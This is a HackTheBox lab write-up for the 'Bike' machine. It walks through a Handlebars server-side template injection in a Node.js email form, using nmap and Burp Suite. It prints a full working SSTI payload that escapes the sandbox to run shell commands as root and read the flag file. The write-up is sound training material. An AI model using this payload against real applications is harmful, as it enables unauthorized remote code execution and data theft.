# Bike — HackTheBox Writeup

**Platform:** HackTheBox · Starting Point  
**Difficulty:** Very Easy | **OS:** Linux  
**Vulnerability:** SSTI — Server-Side Template Injection  
**Template Engine:** Handlebars (Node.js)  
**Date:** February 12, 2026

---

## Overview

Bike is a Linux machine running a Node.js web app with an email input form.
The field does not sanitize user input, making it vulnerable to **SSTI (Server-Side Template Injection)** — the user's input gets executed directly by the **Handlebars** template engine.

By exploiting this with Burp Suite we get RCE directly as `root`, with no privilege escalation needed.

---

## Vulnerability found

**SSTI on Handlebars (Node.js)** — the email form field does not filter input. By injecting a Handlebars payload, the server executes it as code, allowing arbitrary system commands.

> Handlebars blocks `require()` directly, but it can be bypassed using `process.mainModule.require()`.

---

## Steps

### 1. Nmap scan

Quick scan on all ports, then detailed scan:

```bash
nmap -p- 10.129.1.165
nmap -sV -sC -p 22,80 10.129.1.165
```

| Port | Service | Version |
|------|---------|---------|
| 22/tcp | SSH | OpenSSH 8.2p1 Ubuntu |
| 80/tcp | HTTP | Node.js (Express) |

---

### 2. Identifying the SSTI vulnerability

I open `http://10.129.1.165` in the browser — I find a form with an email field.

To test for SSTI I inject the classic payload:

```
{{7*7}}
```

The server responds with an **error** that reveals the path:
```
/root/Backend/node_modules/handlebars/
```

This confirms two things:
- The template engine is **Handlebars**
- The app is vulnerable to SSTI because it's trying to process my input as code ✅

---

### 3. Exploitation with Burp Suite

#### 3a. Intercept the request

I open Burp Suite, enable the proxy (**Intercept ON**), open the built-in browser and navigate to `http://10.129.1.165`.  
I enter `test@test.com` and click Submit. Burp intercepts the POST request:

```
email=test%40test.com&action=Submit
```

#### 3b. Send to Repeater

Right-click on the intercepted request → **Send to Repeater** → Forward.

#### 3c. Encode the payload in Decoder

I go to Burp's **Decoder** tab and paste the Handlebars SSTI payload for RCE:

```handlebars
{{#with "s" as |string|}}
  {{#with "e"}}
    {{#with split as |conslist|}}
      {{this.pop}}
      {{this.push (lookup string.sub "constructor")}}
      {{this.pop}}
      {{#with string.split as |codelist|}}
        {{this.pop}}
        {{this.push "return process.mainModule.require('child_process').execSync('id').toString();"}}
        {{this.pop}}
        {{#each conslist}}
          {{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}
        {{/each}}
      {{/with}}
    {{/with}}
  {{/with}}
{{/with}}
```

I select **Encode as URL** in the Decoder.

> Why URL-encode? Because the payload contains special characters (`{`, `}`, `|`, `"`) that would break the HTTP request if sent raw.

#### 3d. Send from Repeater

In the Repeater I replace the `email` field value with the URL-encoded payload and click **Send**.

The response confirms RCE as root:

```
uid=0(root) gid=0(root) groups=0(root)
```

✅

---

### 4. Reading the flag

I modify the payload by replacing the `id` command with `cat /root/flag.txt`, re-encode it as URL and send it again from the Repeater:

```
...execSync('cat /root/flag.txt').toString();...
```

**Flag obtained** ✅

---

## Lessons learned

- **SSTI** — when user input ends up inside a template engine without sanitization, it can be executed as code. Always test with `{{7*7}}` or `${7*7}` depending on the context
- **Identify the template engine** — the server error revealed the Handlebars path. Verbose errors are a goldmine of information
- **Handlebars blocks `require()`** directly, but it can be bypassed with `process.mainModule.require('child_process')` — a technique specific to this engine
- **Burp Suite** — Proxy to intercept, Repeater to modify and replay requests, Decoder to encode/decode payloads in URL/Base64/etc.
- On this machine the process already runs as `root` — RCE = instant root, no escalation needed

---

*Writeup by Olga · HackTheBox Starting Point · February 12, 2026*
